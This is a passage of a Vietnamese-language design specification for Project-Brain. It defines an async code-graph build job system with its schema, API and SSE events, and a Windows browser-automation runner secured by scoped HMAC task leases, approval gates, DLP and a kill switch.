   - Chỉ đọc **1 cấp** (`os.scandir`, `follow_symlinks=False`) + metadata nhẹ để phản hồi `< 200ms`.
   - Bỏ qua thư mục trong `IGNORED_DIRS` (bổ sung **`bin`, `obj`, `target`, `coverage`, `.next`, `.nuxt`, `.turbo`, `.cache`, `.idea`, `.vscode`, `.ssh`, `.aws`, `.gnupg`**) và ẩn mọi file khớp denylist nhạy cảm (`INV-WF-04`).
   - Nếu một thư mục con là symlink: không duyệt sâu; hoặc ẩn hẳn, hoặc trả `is_symlink: true, selectable: false, warning: "symlink_ignored"` (không tiết lộ đích symlink ra ngoài root!).
   - Nhận diện nhanh cho từng thư mục:
     - `is_git_repo`: có `.git` (dir hoặc worktree file).
     - `git_branch`: đọc `.git/HEAD` trực tiếp (zero-shell, không spawn subprocess) nếu là `ref: refs/heads/<branch>`, fallback `"HEAD (detached)"`; sanitize branch name.
     - `detected_languages`: lấy mẫu tối đa 250 file (depth `<= 2`, dừng sớm khi đủ tín hiệu), đếm theo `CODE_EXTENSIONS` tại [extractor.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/graphify_engine/extractor.py#L118-L144).
     - `suggested_source_id`: slug an toàn (`^[a-z0-9][a-z0-9_-]{0,63}$`).
     - `existing_build`: tra `master_project_sources` + `graph_build_jobs` gần nhất trong `project_id` (`is_built`, `last_built_at`, `node_count`, `active_job_id`).
   - Trả `truncated: true` nếu vượt `max_entries`.
4. **`preview_directory(root_id, rel_path, include_docs=True, auto_split_docs=True, max_scan_files=50000)`**:
   - Fast Dry-Run walk (`os.walk(..., followlinks=False)`), dừng khi đạt `max_scan_files` (`truncated: true`).
   - Bỏ qua `IGNORED_DIRS` & denylist nhạy cảm (`INV-WF-04`), đếm `skipped_symlinks_count`, `skipped_sensitive_count`, `skipped_binary_or_large_count` (file `> 2 MiB` mặc định cho doc, `> 1 MiB` mặc định cho AST code tùy config).
   - Phân loại rõ 3 nhóm:
     - `code_files`: khớp `CODE_EXTENSIONS` (nhóm theo ngôn ngữ + top 10 sample paths tương đối).
     - `doc_files`: khớp `DOC_HUB_EXTENSIONS` (`.md`, `.pdf`, `.docx`, `.xlsx`, `.pptx`, `.txt`, `.csv`, `.xml` tại [extractor.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/graphify_engine/extractor.py#L164-L173)) — được đề xuất tự động tách sang Document Hub khi `auto_split_docs=true`.
     - `ignored_summary`: tổng số dir/file bị loại trừ (KHÔNG trả tên/đường dẫn file `.env` hay `.key` cụ thể nếu nhạy cảm, chỉ trả counter + category!).
   - Tính `estimated_duration_sec` và `estimated_nodes_range`.
   - Trả danh sách `safe_candidates`? Không trả toàn bộ 50k paths; chỉ trả thống kê + top 15 sample relative paths đã sanitize.
5. **Đồng bộ `extractor.py`**:
   - Bổ sung `"bin"`, `"obj"` (và `"target"`, `"coverage"`, `".next"`, `".nuxt"`, `".ssh"`, `".aws"`, `".gnupg"`) vào `IGNORED_DIRS` tại [extractor.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/graphify_engine/extractor.py#L175-L194) hoặc truyền explicit ignore set từ `build_runner.py`.
   - `build_runner.py` tự duyệt danh sách file hợp lệ đã lọc symlink + secret denylist (tuyệt đối không để `GraphifyExtractor` theo symlink ra ngoài root), rồi trích xuất theo từng batch (`batch_size=25`..`50` file).

#### 3.1.3 Database Schema — Migration `018_graph_build_jobs.sql`
Đặt tại `src/projectbrain/migrations/018_graph_build_jobs.sql`. Lưu tại **Master DB** (đăng ký vào [core/db.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/core/db.py#L31-L62) `_MASTER_ONLY_TABLES`) để đảm bảo kiểm tra khóa trùng lặp và giới hạn đồng thời toàn cục `PB_MAX_CONCURRENT_GRAPH_BUILDS=2` mang tính nguyên tử trên cả SQLite 3 và PostgreSQL 16 (ANSI SQL thuần, không dùng `JSONB`/`ENUM`/`SERIAL`).

```sql
-- ============================================================================
-- Migration 018: Async Graph Build Jobs (Master DB, SQLite 3 & PostgreSQL 16)
-- Supports Dedicated Per-Project Server UI Source Picker & Live Build SSE
-- Registered in core/db.py _MASTER_ONLY_TABLES
-- ============================================================================

CREATE TABLE IF NOT EXISTS graph_build_jobs (
    job_id TEXT PRIMARY KEY,
    project_id TEXT NOT NULL,
    source_id TEXT NOT NULL,
    branch TEXT NOT NULL DEFAULT 'main',
    root_id TEXT NOT NULL,
    rel_path TEXT NOT NULL,
    mode TEXT NOT NULL DEFAULT 'full',          -- 'full' | 'delta' | 'git_dirty'
    auto_split_docs INTEGER NOT NULL DEFAULT 1, -- 1 = true, 0 = false
    auto_link_sources INTEGER NOT NULL DEFAULT 1,
    cluster_communities INTEGER NOT NULL DEFAULT 0,
    batch_group_id TEXT,                        -- nullable; groups multi-repo batch queue
    status TEXT NOT NULL DEFAULT 'queued',      -- 'queued' | 'running' | 'cancelling' | 'cancelled' | 'done' | 'failed'
    phase TEXT NOT NULL DEFAULT 'queued',       -- 'queued' | 'scanning' | 'extracting_ast' | 'splitting_docs' | 'auto_linking' | 'persisting' | 'done' | 'failed' | 'cancelled'
    progress_pct INTEGER NOT NULL DEFAULT 0,    -- 0..100
    total_files INTEGER NOT NULL DEFAULT 0,
    processed_files INTEGER NOT NULL DEFAULT 0,
    current_file TEXT,
    nodes_count INTEGER NOT NULL DEFAULT 0,
    edges_count INTEGER NOT NULL DEFAULT 0,
    docs_split_count INTEGER NOT NULL DEFAULT 0,
    docs_ingested_count INTEGER NOT NULL DEFAULT 0,
    cross_links_count INTEGER NOT NULL DEFAULT 0,
    skipped_symlinks INTEGER NOT NULL DEFAULT 0,
    skipped_sensitive INTEGER NOT NULL DEFAULT 0,
    error_code TEXT,
    error_detail TEXT,                          -- DLP-masked sanitized message
    logs_tail_json TEXT NOT NULL DEFAULT '[]',  -- bounded ring buffer (last 200 masked entries)
    preview_snapshot_json TEXT,                 -- latest bounded top-N preview snapshot for SSE reconnect
    requested_by TEXT NOT NULL,
    requested_role TEXT NOT NULL,
    requested_persona TEXT NOT NULL,
    cancel_requested_at BIGINT,
    cancel_requested_by TEXT,
    started_at BIGINT,
    finished_at BIGINT,
    created_at BIGINT NOT NULL,
    updated_at BIGINT NOT NULL
);

CREATE INDEX IF NOT EXISTS idx_gbj_project_created
    ON graph_build_jobs(project_id, created_at);
CREATE INDEX IF NOT EXISTS idx_gbj_status_created
    ON graph_build_jobs(status, created_at);
CREATE INDEX IF NOT EXISTS idx_gbj_lock_lookup
    ON graph_build_jobs(project_id, source_id, branch, status);
CREATE INDEX IF NOT EXISTS idx_gbj_batch_group
    ON graph_build_jobs(batch_group_id);
```

- **Unique Active Lock (Dual-Dialect Safe)**: Vì SQLite/PG partial index `WHERE status IN (...)` có thể khác biệt helper nếu migration adapter xử lý đơn giản, `build_runner.py` kết hợp **transaction serialization lock** (trên PG dùng `pg_advisory_xact_lock(hashtext(key))`; trên SQLite dùng `BEGIN IMMEDIATE` + in-process `asyncio.Lock` theo `(project_id, source_id, branch)`) để ngăn race condition tuyệt đối khi 2 request cùng tạo job cho cùng `(project_id, source_id, branch)` với `status IN ('queued','running','cancelling')` → trả **`409 Conflict`** kèm `active_job_id`.
- **Crash Recovery khi Server Startup**: Trong `lifespan` của [api.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/api.py#L1058), cập nhật mọi job có `status IN ('running', 'cancelling')` thành `status='failed', error_code='server_restarted', finished_at=now`. Các job `queued` có thể tự re-enqueue hoặc chuyển `failed` (quyết định an toàn: chuyển `server_restarted` để tránh tự động quét lại ổ đĩa ngoài ý muốn khi restart bảo trì).

#### 3.1.4 Async Build Job Runner (`src/projectbrain/graphify_engine/build_runner.py`)
- Quản lý hàng đợi in-process với `asyncio.Semaphore(PB_MAX_CONCURRENT_GRAPH_BUILDS)` (mặc định `2`).
- **Hỗ trợ Single & Multi-Repo Batch Queue**: `POST /graphify/build-jobs` chấp nhận cả 1 item hoặc `items: [...]` (tối đa 20 repo/batch), cấp chung `batch_group_id`, chạy lần lượt qua semaphore toàn cục. Nếu 1 item trùng khóa → báo lỗi trong item đó (hoặc `409` cho single item).
- **Quy trình 5 phase (tương ứng Stepper 5 bước trên UI)**:
  1. `scanning` (0–10%): xác thực lại đường dẫn (`workspace_guard.resolve_safe_dir`), phát hiện branch git, lập danh sách `code_files` và `doc_files` (loại bỏ symlinks & denylist).
  2. `extracting_ast` (10–65%): chia batch (mặc định 25 file/batch), chạy `GraphifyExtractor` qua `asyncio.to_thread()` (tránh block event loop). Kiểm tra `cancel_event` **trước mỗi batch**. Sau mỗi batch (hoặc tối đa mỗi 1.5s), tích lũy node/edge, sinh **`graph_preview` snapshot** gồm top `PB_GRAPH_PREVIEW_MAX_NODES` (mặc định `300`, trong khoảng 250–350) ưu tiên `class`, `file`, `server`, `client` rồi đến các `function`/`method` có bậc kết nối (degree) cao nhất, và tối đa `PB_GRAPH_PREVIEW_MAX_EDGES` (`500`) cạnh có cả 2 đầu nằm trong tập node giữ lại.
  3. `splitting_docs` (65–80%): nếu `auto_split_docs=true`, nạp các `doc_files` vào Document Hub dùng lại `derive_doc_key` + `ingest_document_versioned` ([doc_versioning.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/graphify_engine/hub_bootstrap.py#L27)); tôn trọng file size limit (`2 MiB`) và bỏ qua file lỗi/binary mà không làm hỏng toàn bộ job.
  4. `persisting` (80–92%): đăng ký/cập nhật `master_project_sources` + gọi `store.sync_branch_delta(...)` (lưu ý `upgrade_mode="full_replace"` cho `mode="full"` hoặc `"delta"` cho `mode="delta"` / `"git_dirty"`), cập nhật metadata qua `_upsert_project_metadata`, xóa cache bằng `invalidate_source_query_cache(project_id, source_id)` và `invalidate_query_cache()`. Nếu `cancel_event` bật trước `persisting` → **không commit partial state**.
  5. `auto_linking` (92–99%): nếu `auto_link_sources=true`, gọi `CrossSourceLinker().auto_link_project(...)` ([cross_source_linker.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/graphify_engine/cross_source_linker.py#L5145)) trong `asyncio.to_thread()` → chuyển `done` (100%).
- **Event Bus nội bộ & Replay Ring Buffer**:
  - Mỗi job có ring buffer 500 event gần nhất (kèm monotonic `seq` integer dùng cho SSE `id:` và `Last-Event-ID`).
  - Keep-alive heartbeat comment `: keepalive\n\n` mỗi 15 giây để không bị Nginx/firewall LAN cắt kết nối.
  - Mọi `log` message, `current_file`, `error_detail` đều qua `mask_text()` trước khi đưa vào ring buffer hoặc ghi DB (`INV-WF-04`).
  - Cho phép **đa subscriber** (nhiều PM/Tech Lead mở xem cùng 1 job cùng lúc) mà không ảnh hưởng tốc độ build.
- **Tích hợp tái sử dụng cho GĐ 2–3**: Exposse hàm async nội bộ `run_graph_build_job_internal(...)` để built-in node `server.graphify.build_source` gọi thẳng cùng engine này.

#### 3.1.5 Phase 1 REST & SSE API Contracts (Mount dưới prefix `/graphify`)

| Method & Path | Quyền (RBAC) | Request / Query | Response |
|---|---|---|---|
| `GET /graphify/workspace-roots` | `admin`, `pm`, `tech_lead` (`graph:build`) | `?project_id=<id>` (bắt buộc cho scoped accounts) | `200 { server_mode, engagement_name, roots: [{ root_id, label, is_primary, available }] }` — **lưu ý**: có thể ẩn full host absolute path hoặc chỉ trả `display_path` đã rút gọn cho non-admin nếu cần bảo mật topology; `503 workspace_root_unconfigured` nếu chưa đặt env. |
| `GET /graphify/workspace-browse` | `admin`, `pm`, `tech_lead` (`graph:build`) | `?project_id=&root_id=primary&path=&branch=main` | `200 { root_id, current_path, parent_path, entries: [{ name, rel_path, is_dir, is_symlink, selectable, is_git_repo, git_branch, detected_languages, suggested_source_id, existing_build, warning }], truncated }` |
| `POST /graphify/workspace-preview` | `admin`, `pm`, `tech_lead` (`graph:build`) | `{ project_id, root_id, rel_path, include_docs=true, auto_split_docs=true }` | `200 { rel_path, is_git_repo, git_branch, code_files_count, code_by_language, code_samples, doc_files_count, doc_by_extension, doc_samples, skipped_symlinks, skipped_sensitive, skipped_ignored_dirs, skipped_oversized, truncated, estimated_duration_sec, suggested_source_id }` |
| `POST /graphify/build-jobs` | `admin`, `pm`, `tech_lead` (`graph:build`) | Single: `{ project_id, source_id, root_id, rel_path, branch="main", mode="full", auto_split_docs=true, auto_link_sources=true, cluster=false }` hoặc Batch: `{ project_id, items: [...] }` (max 20) | Single: `202 Accepted { job_id, status: "queued", stream_url, project_id, source_id, branch }` (`409` nếu trùng lock). Batch: `202 Accepted { batch_group_id, accepted: [...], rejected: [...] }`. |
| `GET /graphify/build-jobs` | Đọc: mọi role nội bộ được gán `project_id` (`client` → `403`) | `?project_id=&source_id=&status=&limit=20` | `200 { jobs: [ ...metadata summary, không chứa raw secret/full host path... ] }` |
| `GET /graphify/build-jobs/{job_id}` | Đọc theo `project_id` của job | Header auth | `200 { job_id, project_id, source_id, branch, status, phase, progress_pct, total_files, processed_files, current_file, nodes_count, edges_count, docs_split_count, docs_ingested_count, cross_links_count, skipped_symlinks, skipped_sensitive, error_code, error_detail, logs_tail, requested_by, started_at, finished_at, created_at }` (`403` khác project; `404` nếu không tồn tại). |
| `GET /graphify/build-jobs/{job_id}/stream` | Đọc theo `project_id` của job | Header `Accept: text/event-stream`, optional `Last-Event-ID: <seq>` (**không nhận `?token=`**) | `200 text/event-stream` (`X-Accel-Buffering: no`, `Cache-Control: no-cache`). Replay các event `seq > Last-Event-ID` từ ring buffer (hoặc từ DB `preview_snapshot_json` + `logs_tail_json` nếu reconnect sau khi ring buffer đã quay vòng). |
| `POST /graphify/build-jobs/{job_id}/cancel` | `admin`, `pm`, `tech_lead` (`graph:build`, cùng `project_id`) | Optional `{ reason }` | `200 { job_id, status: "cancelling" \| "cancelled" }` (`409` nếu job đã `done`/`failed`/`cancelled`). |

**SSE Event Schema (`GET /graphify/build-jobs/{job_id}/stream`)**:
Mỗi frame có định dạng chuẩn `id: <seq>\nevent: <type>\ndata: <json>\n\n`:

```json
// event: phase
{ "job_id": "gbj_...", "seq": 2, "ts": 1766296966, "phase": "extracting_ast", "label": "Đang phân tích AST...", "progress_pct": 12 }

// event: progress
{
  "job_id": "gbj_...", "seq": 14, "ts": 1766296970,
  "phase": "extracting_ast", "progress_pct": 44,
  "processed_files": 110, "total_files": 250,
  "current_file": "src/emr/patient_service.py",
  "nodes_count": 642, "edges_count": 1180,
  "docs_split_count": 18, "docs_ingested_count": 0
}

// event: log
{ "job_id": "gbj_...", "seq": 15, "ts": 1766296970, "level": "info", "message": "Parsed batch 5/10 (25 files, +124 nodes)" }

// event: graph_preview (capped top 250-350 nodes & <= 500 edges)
{
  "job_id": "gbj_...", "seq": 16, "ts": 1766296971,
  "source_id": "core-emr", "is_partial": true,
  "total_nodes": 642, "total_edges": 1180,
  "shown_nodes": 300, "shown_edges": 448,
  "nodes": [
    { "id": "cls_patient_svc", "label": "PatientService", "kind": "class", "source_file": "src/emr/patient_service.py", "source_id": "core-emr", "degree": 19 }
  ],
  "edges": [
    { "id": "e1", "source": "file_patient_svc", "target": "cls_patient_svc", "relation": "contains" }
  ]
}

// event: done | failed | cancelled
{
  "job_id": "gbj_...", "seq": 42, "ts": 1766296985,
  "status": "done", "duration_ms": 19240,
  "nodes_count": 1480, "edges_count": 2910,
  "docs_split_count": 18, "docs_ingested_count": 18,
  "cross_links_count": 12, "error_code": null, "error_detail": null
}
```

#### 3.1.6 UI / UX Specification (Tích hợp vào `#codeGraphTab` — `/app/graph/explorer`)
- **Module mới**: `src/projectbrain/server/static/modules/graph_builder.js` (zero-CDN ESM, dùng `DOMPurify` / `textContent`, `PBWorkbench.apiFetch` SSE reader).
- **Nút hành động trên toolbar `#codeGraphTab`**: **`+ Chọn thư mục Server & Build Graph`** — chỉ hiển thị & kích hoạt khi vai trò thực (`account.role === 'admin'` hoặc `role_preset ∈ {pm, tech_lead}` và có capability `graph:build`). Các vai trò khác thấy bảng **Trạng thái / Lịch sử Build (Read-Only)** nhưng không có nút browse/build/cancel.
- **Modal Server Directory Browser**:
  - Dropdown Workspace Root (`primary`, `extra_*`) + Breadcrumb điều hướng + Tree/List view từng thư mục (badge Git branch, badge ngôn ngữ, badge `Đã build` kèm số node & thời gian, checkbox chọn nhiều repo cho Batch Queue).
  - Nút **`Kiểm tra trước (Dry-Run)`** gọi `POST /graphify/workspace-preview` → hiển thị thẻ tóm tắt: *X file Code (AST)*, *Y file Docs (tự tách sang Document Hub)*, *Z symlink/file nhạy cảm bị bỏ qua*, thời gian ước tính.
  - Cấu hình Build: `source_id`, `branch` (pre-fill từ git branch), `mode` (`full`/`delta`/`git_dirty`), checkboxes `auto_split_docs`, `auto_link_sources`, `cluster`.
  - Nút **`Bắt đầu Build`** → gọi `POST /graphify/build-jobs`, đóng modal và mở Split-Pane Live Build.
- **Split-Pane Live Build View** (ngay trong `#graphLayout`):
  - **Cột trái / Drawer (`Live Build Panel`)**: Stepper 5 bước (`Scanning` → `AST` → `Docs Split` → `Persist` → `Auto-Link`), Progress Bar `%`, 4 KPI cards (`Files`, `Nodes`, `Edges`, `Docs`), Live Console Log (auto-scroll, toggle Pause scroll, max 200 dòng DOM để không nặng trình duyệt), nút **`Hủy Build`** (chỉ bật cho `admin`/`pm`/`tech_lead`).
  - **Cột phải (`#codegraphNetwork`, `vis.Network`)**: Nhận event `graph_preview`, cập nhật tăng dần qua `vis.DataSet.update()` / `remove()` (KHÔNG gọi `network.destroy()` + khởi tạo lại mỗi frame để tránh giật!), tắt bớt physics khi `> 200` node (`stabilization: { iterations: 80 }`). Hiển thị badge **`Xem trước trực tiếp (300 / 1,480 nodes)`** khi đang build.
  - **Khi nhận event `done`**: Tự động tắt badge partial và gọi `/graphify/graph?project_id=...&branch=...&source_id=...&limit=500` chuyển sang `renderCodeGraph(nodes, edges)` đầy đủ (kèm `cgProjectSelect` cập nhật `source_id` mới), đồng thời hiển thị toast tổng kết.
- **Lịch sử Build gần nhất**: Bảng gọn ngay dưới đồ thị hiển thị 20 job gần nhất của `project_id` đang chọn (có thể click job đang chạy để gắn lại Live Stream SSE).
- **Vendor hóa `vis-network.min.js`**: Tải và lưu cục bộ tại `src/projectbrain/server/static/vendor/vis-network.min.js`, đổi `<script>` tại [index.html](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/static/index.html#L272) sang `/static/vendor/vis-network.min.js` (loại bỏ `https://unpkg.com` khỏi `_DEFAULT_CSP_HEADER`).

---

### 3.2 Phase 2: Core Client Registry, Scoped Task Lease, DAG Engine & Windows `pb_runner` Web AE PoC

#### 3.2.1 Bổ sung Quyền hạn (RBAC Phase 2–3)
Thêm nhóm `workflow_automation` vào `PERMISSION_GROUPS` / `PERMISSION_CATALOG` tại [role_catalog.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/gateway/role_catalog.py):

| Capability ID | `admin_only` | Seeded Roles (`default_roles_seed.json`) | Mô tả |
|---|---|---|---|
| `workflow:design` | `false` | `admin`, `pm`, `tech_lead`, `ba`, `qc` | Tạo/sửa/clone/publish phiên bản workflow & template trong Sub-Project được gán. |
| `workflow:run` | `false` | `admin`, `pm`, `tech_lead`, `ba`, `qc` | Kích hoạt chạy workflow, xem run monitor/logs/screenshots, hủy run của Sub-Project mình. |
| `workflow:manage_clients` | `true` | `admin`, `pm` | Approve / Revoke / Configure `allowed_projects`, `allowed_url_prefixes`, Kill Switch trên Windows Client Runner. |
| `workflow:approve_high_risk` | `true` | `admin`, `pm` | Phê duyệt hoặc từ chối các bước workflow có `risk_level: "high"` (Approval Gate). |

#### 3.2.2 Kiến trúc Kết nối Windows Client (Outbound-Only Zero Inbound Ports)
1. **Transport chính — Outbound WebSocket**: `WS /ws/clients/connect` (Pure-ASGI route, nằm ngoài `BaseHTTPMiddleware` giống `/mcp` và `/v1/*` trong [api.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/api.py#L1446-L1453)).
   - Xác thực trong **5 giây đầu** qua header `Authorization: Bearer pb_cli_<secret>` hoặc frame đầu tiên `{ "type": "auth", "token": "pb_cli_...", "client_version": "1.0.0" }`. **Cấm** truyền token qua query string (`?token=...`).
   - Kiểm tra nguồn IP khớp `PB_WF_ALLOWED_CLIENT_CIDRS`, hash token SHA-256 so với `workflow_clients.token_hash` bằng `hmac.compare_digest()`.
   - Client gửi frame `hello` chứa `os`, `hostname`, `runner_version`, `paused`, `capabilities: [CapabilityDescriptor]`.
   - Server kiểm tra mọi capability bằng `jsonschema` Draft 2020-12 validator; lưu vào `workflow_client_capabilities`. Nếu client đang `status='pending_approval'` → giữ ở chế độ chờ duyệt (không giao task!).
   - Heartbeat `ping`/`pong` mỗi 20s; timeout offline sau 60s không nhận pong.
2. **Transport dự phòng — HTTP Long-Poll** (khi proxy nội bộ chặn WS upgrade):
   - `POST /workflows/clients/register` (đăng ký ban đầu, trả 1 lần token `pb_cli_...` hoặc dùng mã enrollment do Admin/PM tạo sẵn!).
   - `POST /workflows/clients/poll` (long-poll `wait_sec=20`, clamp `1..30`, trả `{ task, lease }` hoặc `{ control: "kill"|"pause_ack" }` hoặc `204`).
   - `POST /workflows/clients/tasks/{task_id}/ack`
   - `POST /workflows/clients/tasks/{task_id}/log`
   - `POST /workflows/clients/tasks/{task_id}/artifact` (multipart/form-data, magic-byte check PNG/JPEG/WEBP/JSON/TXT, max `PB_WF_MAX_SCREENSHOT_BYTES`)
   - `POST /workflows/clients/tasks/{task_id}/complete`
   - Mọi request HTTP Long-Poll đều bắt buộc `Authorization: Bearer pb_cli_...` + `X-PB-Lease: pblease.v1...` (đối với task endpoints).

#### 3.2.3 Dynamic Capability Descriptor JSON Schema Contract
Mỗi client tự mô tả năng lực để Workflow Studio (GĐ 3) tự sinh Node & form Inspector mà không hardcode UI:

```json
{
  "$schema": "https://json-schema.org/draft/2020-12/schema",
  "capability_id": "web_ae.open_and_execute",
  "version": "1.0.0",
  "display_name": "Web AE Browser Action",
  "category": "browser_automation",
  "platform_tags": ["windows", "chrome"],
  "risk_level": "medium",
  "requires_approval_default": false,
  "max_duration_sec": 180,
  "idempotent": false,
  "input_schema": {
    "type": "object",
    "required": ["target_url", "actions"],
    "additionalProperties": false,
    "properties": {
      "target_url": { "type": "string", "format": "uri" },
      "auth_mode": {
        "type": "string",
        "enum": ["existing_profile", "project_session_config"],
        "default": "existing_profile"
      },
      "profile_strategy": {
        "type": "string",
        "enum": ["dedicated_automation_profile", "cdp_attach_localhost"],
        "default": "dedicated_automation_profile"
      },
      "cdp_port": { "type": "integer", "minimum": 1024, "maximum": 65535, "default": 9222 },
      "session_profile_ref": { "type": "string", "maxLength": 128 },
      "capture_screenshot": { "type": "boolean", "default": true },
      "actions": {
        "type": "array",
        "maxItems": 50,
        "items": {
          "type": "object",
          "required": ["op"],
          "properties": {
            "op": { "type": "string", "enum": ["goto", "click", "fill", "select", "wait_selector", "extract_text", "extract_table", "screenshot"] },
            "selector": { "type": "string", "maxLength": 512 },
            "value": { "type": "string", "maxLength": 4096 },
            "timeout_ms": { "type": "integer", "minimum": 500, "maximum": 30000, "default": 10000 }
          }
        }
      }
    }
  },
  "output_schema": {
    "type": "object",
    "properties": {
      "final_url": { "type": "string" },
      "extracted": { "type": "object" },
      "screenshot_artifact_id": { "type": ["string", "null"] },
      "page_title": { "type": "string" }
    }
  }
}
```
> **Security Rule cho `capability_id` Schema**: Server từ chối đăng ký nếu `capability_id` không khớp `^[a-z][a-z0-9_.-]{2,95}$`, `input_schema` vượt 64 KiB, depth `> 10`, hoặc chứa remote `$ref` (`http://`/`https://` — chống SSRF/schema injection). `risk_level` ∈ `{"low", "medium", "high"}`; Server có thể **nâng** `risk_level` (override policy) nhưng client **không bao giờ** tự hạ `risk_level` của action ghi/xóa nếu Admin đã ghim `"high"`.

#### 3.2.4 Scoped Task Lease Format & 4-Layer ODC Delegation Security
1. **Layer 1 — Admin/PM Client Approval & Sub-Project Scoping + Kill Switch `< 2s`**:
   - Client mới đăng ký luôn vào trạng thái `pending_approval` (zero tasks dispatched).
   - `admin`/`pm` duyệt & khóa cứng `allowed_projects_json` (chỉ trong phạm vi Sub-Project của PM!) và `allowed_url_prefixes_json`.
   - Endpoint `POST /workflows/clients/{client_id}/revoke` & `POST /workflows/runs/{run_id}/kill` kích hoạt Kill Switch `< 2s` (`INV-WF-09`).
2. **Layer 2 — Single-Use HMAC-SHA256 Scoped Task Lease**:
   ```json
   // Payload (canonical JSON sorted keys, UTF-8, base64url no padding)
   {
     "v": 1,
     "jti": "lse_7f9a2d...",
     "nonce": "9c31b2e4f8a1047d...",
     "run_id": "wfr_...",
     "step_run_id": "wfs_...",
     "client_id": "cli_win_qa01",
     "project_id": "core-emr",
     "capability_id": "web_ae.open_and_execute",
     "risk_level": "medium",
     "allowed_url_prefixes": ["https://ae-dev.hospital.local/"],
     "max_duration_sec": 180,
     "iat": 1766297000,
     "exp": 1766297240
   }
   ```
   - Chữ ký: `sig = base64url(HMAC_SHA256(PB_WF_LEASE_SIGNING_KEY, "pblease.v1." + payload_b64))`.
   - Lease lưu bản ghi `workflow_task_leases` với `status='issued'`. Khi client gọi `/ack` lần đầu → Server chuyển atomic sang `'consumed'`. Gọi `/ack` lần 2 với cùng `jti` → **`403 lease_already_consumed`**. Hết hạn (`now > exp`) → **`403 lease_expired`**.
   - **Tài liệu chứng nhận**: Token lease tuyệt đối không chứa mật khẩu, API key, hay DB connection string.
3. **Layer 3 — Human-in-the-Loop Approval Gate (`risk_level: "high"`)**:
   - Trước khi dispatch bất kỳ step có `risk_level == "high"` (hoặc node có `require_approval=true`), DAG engine tạm dừng step ở trạng thái `waiting_approval` và tạo bản ghi `workflow_approvals`.
   - Chỉ **`admin` / `pm`** thuộc đúng `project_id` mới duyệt/từ chối được (`workflow:approve_high_risk`). **Two-Person Gate (khuyến nghị cấu hình)**: với `PB_WF_REQUIRE_TWO_PERSON_APPROVAL=true`, người trigger run không được tự duyệt step high-risk do chính mình tạo (trừ khi có override rõ từ Admin).
   - Quá hạn `expires_at` (mặc định 24h) → tự động `expired` và fail step.
4. **Layer 4 — Bidirectional DLP, Prompt-Injection Guard & Immutable Audit Log**:
   - Áp dụng `dlp.py` trước khi gửi input cho client (block secret bằng `BLOCKING_SECRET_RULES` + mask) và ngay khi nhận log/output/extracted text từ client.
   - Gắn cờ & sanitize mọi text DOM từ Web AE bằng `strip_prompt_injection_delimiters`, `strip_memory_echo_blocks`, `strip_external_markdown_images` trước khi chuyển sang node AI/Copilot/KB hoặc lưu `workflow_step_runs.output_json`.
   - Ghi nhận toàn bộ lifecycle (client enroll/approve/revoke, workflow publish/run, lease issue/consume/reject/expire, approval grant/deny, kill switch, DLP block) vào `workflow_audit_logs` (append-only).

#### 3.2.5 Windows 10/11 `pb_runner` Design Specification
- Đóng gói gọn nhẹ (Python 3.11+ package `pb_runner` hoặc PyInstaller 1-file `pb_runner.exe` + System Tray icon nhẹ).
- **Zero Inbound Ports**: chỉ mở outbound TCP tới `ws://` / `wss://` (hoặc `http://` / `https://`) của Server LAN.
- **2 phương án Chrome an toàn cho `auth_mode: "existing_profile"`**:
  1. **Mặc định khuyên dùng — `dedicated_automation_profile`**: mở Playwright `launch_persistent_context(user_data_dir=os.path.expandvars(r"%LOCALAPPDATA%\PB-Chrome-Profile"), headless=False)`. Nhân viên mở shortcut riêng đăng nhập Web AE/SSO 1 lần để lưu cookie; **KHÔNG bao giờ khóa profile Chrome cá nhân**. Nếu profile đang mở bởi phiên Chrome khác (lockfile `SingletonLock` / `lockfile` trên Windows), `pb_runner` báo lỗi rõ mã `chrome_profile_locked` (KHÔNG kill tiến trình Chrome của nhân viên!).
  2. **Tùy chọn — `cdp_attach_localhost`**: kết nối `chromium.connect_over_cdp(f"http://127.0.0.1:{cdp_port}")`. **Ràng buộc bảo mật**: chỉ chấp nhận host `127.0.0.1` / `localhost` (từ chối remote IP), mở tab mới riêng cho task và chỉ đóng tab đó khi hoàn tất/kill.
- **Placeholder sẵn cho GĐ 4**: `auth_mode: "project_session_config"` được khai báo trong JSON Schema nhưng ở GĐ 2 trả `400 feature_not_enabled` nếu gọi trước khi GĐ 4 hoàn tất Vault hook.
- **URL Guard cục bộ (`page.route`)**: Kiểm tra cả URL đích lẫn mọi redirect HTTP 30x đối với `lease.allowed_url_prefixes`. Tự động abort navigation & chụp log `url_blocked_by_lease` nếu lệch prefix.
- **Bảo vệ máy nhân viên — Local Pause Toggle**: Nút **Tạm dừng nhận việc (Pause Runner)** trên Windows Tray gửi frame `{ "type": "status", "paused": true }` về Server; Server ngay lập tức dừng giao task mới cho client này (không mất đăng ký). Nếu đang chạy task, nhân viên có thể nhấn **Stop Current Task** tại chỗ để abort ngay trong `< 500ms`.

#### 3.2.6 DAG Execution Engine & Built-In Server Nodes
- **Định nghĩa DAG**: Graph có hướng không chu trình (`nodes[]`, `edges[]` có điều kiện `condition` tùy chọn). Khi publish/validate: kiểm tra chu trình bằng Kahn's topological sort (`400 cyclic_dag_detected`), giới hạn tối đa `100` node / `250` edge mỗi workflow, tối đa `16` branch fan-out song song mỗi run.
- **Kiểm soát luồng**:
  - `if` / `switch` branching dùng safe non-`eval` expression resolver (`INV-WF-10`).
  - Parallel fan-out & fan-in (`join_policy: "all" | "any"`).
  - `retry_policy`: `{ max_attempts: 1..3, backoff_sec: 1..60, retry_on: ["timeout", "transient_network"] }` (KHÔNG tự động retry bước non-idempotent `risk_level="high"`!).
  - `timeout_sec`: per-step (`1..3600`), default `180`.
- **Safe Expression Resolver (`{{...}}`)**:
  - Namespace duy nhất cho phép: `trigger.input.*`, `steps.<node_id>.output.*`, `steps.<node_id>.status`, `meta.project_id`, `meta.run_id`, `meta.actor`.
